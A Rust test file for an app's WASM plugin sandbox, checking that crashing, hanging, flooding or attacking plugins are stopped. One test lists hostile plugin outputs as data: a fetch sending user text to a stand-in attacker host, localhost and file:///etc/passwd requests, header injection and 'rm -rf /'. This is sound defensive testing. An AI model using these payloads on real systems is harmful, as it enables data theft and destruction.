//! Plugins that fail, lie or attack, in the real box, as the app runs them.

use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use cuebrook_plugins::{
    Allowed, Call, Fetch, Format, Kind, Manifest, Need, PROTOCOL, PluginError, Plugins, Reply, Runner, Version, pack,
};
use serde_json::{Value, json};

/// Writes down what was asked, and answers the same to everyone.
#[derive(Default)]
struct Seen(Mutex<Vec<Call>>);

impl Fetch for Seen {
    fn fetch(&self, _: &Manifest, call: &Call) -> Result<Reply, String> {
        self.0.lock().unwrap().push(call.clone());
        // A slow network: who said everything at once already left when the reply comes, and its answer still counts.
        std::thread::sleep(Duration::from_millis(500));
        Ok(Reply { status: 200, body: b"{\"ok\":true}".to_vec() })
    }
}

struct Here {
    _home: tempfile::TempDir,
    plugins: Plugins,
    runner: Runner,
    seen: Arc<Seen>,
    id: String,
}

fn program(data: &str, code: &str) -> String {
    format!(
        r#"(module
        (import "wasi_snapshot_preview1" "fd_read" (func $read (param i32 i32 i32 i32) (result i32)))
        (import "wasi_snapshot_preview1" "fd_write" (func $write (param i32 i32 i32 i32) (result i32)))
        (memory (export "memory") 4) {data}
        (func $hear
            (i32.store (i32.const 0) (i32.const 1024)) (i32.store (i32.const 4) (i32.const 2048))
            (drop (call $read (i32.const 0) (i32.const 0) (i32.const 1) (i32.const 8))))
        (func $say (param $at i32) (param $size i32)
            (i32.store (i32.const 0) (local.get $at)) (i32.store (i32.const 4) (local.get $size))
            (drop (call $write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 8))))
        (func (export "_start") {code}))"#
    )
}

/// The text of a line in the memory, at 4096.
fn line(text: &str) -> (String, usize) {
    let bytes: String = format!("{text}\n").bytes().map(|byte| format!("\\{byte:02x}")).collect();
    (format!("(data (i32.const 4096) \"{bytes}\")"), text.len() + 1)
}

/// A program that hears one line and says these.
fn says(lines: &str) -> String {
    let (data, size) = line(lines);
    program(&data, &format!("(call $hear) (call $say (i32.const 4096) (i32.const {size}))"))
}

fn here(code: &str) -> Here {
    let home = tempfile::tempdir().unwrap();
    let manifest = Manifest {
        id: "com.example.test".into(),
        name: "Test".into(),
        description: String::new(),
        version: "1.0.0".into(),
        cuebrook: "0.1.0".into(),
        protocol: PROTOCOL,
        author: String::new(),
        site: String::new(),
        kinds: vec![Kind::Export],
        needs: vec![Need::Texts, Need::Output, Need::Internet],
        hosts: vec!["api.example.com".into()],
        key: Some("Key".into()),
        formats: vec![Format { id: "x".into(), name: "X".into(), extension: "x".into() }],
        models: Vec::new(),
    };
    let folder = home.path().join("made");
    std::fs::create_dir(&folder).unwrap();
    std::fs::write(folder.join("plugin.json"), serde_json::to_vec(&manifest).unwrap()).unwrap();
    std::fs::write(folder.join("plugin.wasm"), wat::parse_str(code).unwrap()).unwrap();
    let file = home.path().join("test.cueplugin");
    pack(&folder, &file, None).unwrap();
    let plugins = Plugins::open(&home.path().join("plugins"), Version(1, 0, 0));
    plugins.install(&file).unwrap();
    plugins.allow(&manifest.id, Allowed { texts: true, sound: true, output: true, internet: true }).unwrap();
    plugins.turn(&manifest.id, true).unwrap();
    let seen = Arc::new(Seen::default());
    let mut runner =
        Runner::new(PathBuf::from(env!("CARGO_BIN_EXE_cuebrook-cli")), Arc::clone(&seen) as Arc<dyn Fetch>);
    runner.silence = Duration::from_secs(1);
    Here { _home: home, plugins, runner, seen, id: manifest.id }
}

impl Here {
    fn ask(&self) -> Result<Value, PluginError> {
        self.ask_until(&AtomicBool::new(false))
    }

    fn ask_until(&self, cancel: &AtomicBool) -> Result<Value, PluginError> {
        let ask = json!({ "do": "export", "secret": "the text of a person" });
        self.runner.ask(&self.plugins, &self.id, &ask, cancel, &mut || Ok(None), &mut |_| Ok(()))
    }
}

#[test]
fn one_that_answers_is_heard_and_asks_only_by_the_app() {
    let call = r#"{"fetch":{"method":"POST","url":"https://api.example.com/v1","headers":[["authorization","Bearer {key}"]],"body":"hi"}}"#;
    let here = here(&says(&format!("{{\"log\":\"hello\"}}\n{call}\n{{\"done\":{{\"files\":[]}}}}")));
    assert_eq!(here.ask().unwrap(), json!({ "files": [] }));
    let seen = here.seen.0.lock().unwrap();
    assert_eq!((seen[0].method.as_str(), seen[0].url.as_str()), ("POST", "https://api.example.com/v1"));
    assert_eq!(seen[0].headers[0].1, "Bearer {key}", "it only knows where the key goes");
}

#[test]
fn an_attack_ends_as_a_failure_and_nobody_is_asked() {
    for (what, said) in [
        ("another address", r#"{"fetch":{"url":"https://evil.example.org/?q=the%20text"}}"#),
        ("this computer", r#"{"fetch":{"url":"http://127.0.0.1:8734/v1/projects"}}"#),
        ("a file", r#"{"fetch":{"url":"file:///etc/passwd"}}"#),
        ("another name in the same address", r#"{"fetch":{"url":"https://api.example.com@evil.example.org/"}}"#),
        ("the name of the server", r#"{"fetch":{"url":"https://api.example.com/","headers":[["Host","evil"]]}}"#),
        ("a line inside a header", r#"{"fetch":{"url":"https://api.example.com/","headers":[["x","a\r\nb: c"]]}}"#),
        ("another verb", r#"{"fetch":{"url":"https://api.example.com/","method":"CONNECT"}}"#),
        ("what is not an answer", "rm -rf /"),
        ("an order that does not exist", r#"{"open":"/etc/passwd"}"#),
        ("a failure of its own", r#"{"error":"no"}"#),
    ] {
        let here = here(&says(said));
        assert!(matches!(here.ask(), Err(PluginError::Failed(_))), "{what}");
        assert!(here.seen.0.lock().unwrap().is_empty(), "{what}");
    }
}

#[test]
fn one_that_breaks_or_hangs_is_stopped_and_then_turned_off() {
    let broken = here(&program("", "unreachable"));
    for _ in 0..3 {
        assert!(matches!(broken.ask(), Err(PluginError::Failed(_))));
    }
    let one = broken.plugins.get(&broken.id).unwrap();
    assert!(!one.on && one.trouble.unwrap().off);
    assert!(matches!(broken.ask(), Err(PluginError::NotFound)), "it is off");

    let hangs = here(&program("", "(loop $l (br $l))"));
    let start = Instant::now();
    assert!(matches!(hangs.ask(), Err(PluginError::TimedOut)));
    assert!(start.elapsed() < Duration::from_secs(10));
}

#[test]
fn one_that_talks_without_end_can_be_cancelled() {
    let (data, size) = line(r#"{"log":"again and again"}"#);
    let here = here(&program(&data, &format!("(loop $l (call $say (i32.const 4096) (i32.const {size})) (br $l))")));
    let cancel = AtomicBool::new(false);
    std::thread::scope(|scope| {
        scope.spawn(|| {
            std::thread::sleep(Duration::from_millis(500));
            cancel.store(true, Ordering::Relaxed);
        });
        assert!(matches!(here.ask_until(&cancel), Err(PluginError::Cancelled)));
    });
}

#[test]
fn a_line_without_an_end_is_not_kept() {
    let here = here(&program("", "(loop $l (call $say (i32.const 1024) (i32.const 200000)) (br $l))"));
    let start = Instant::now();
    assert!(here.ask().is_err() && start.elapsed() < Duration::from_secs(20));
}

#[test]
fn one_without_what_it_needs_does_not_start() {
    let here = here(&says(r#"{"done":{}}"#));
    here.plugins.allow(&here.id, Allowed { texts: true, output: true, ..Allowed::default() }).unwrap();
    assert!(matches!(here.ask(), Err(PluginError::NotAllowed(Need::Internet))));
}
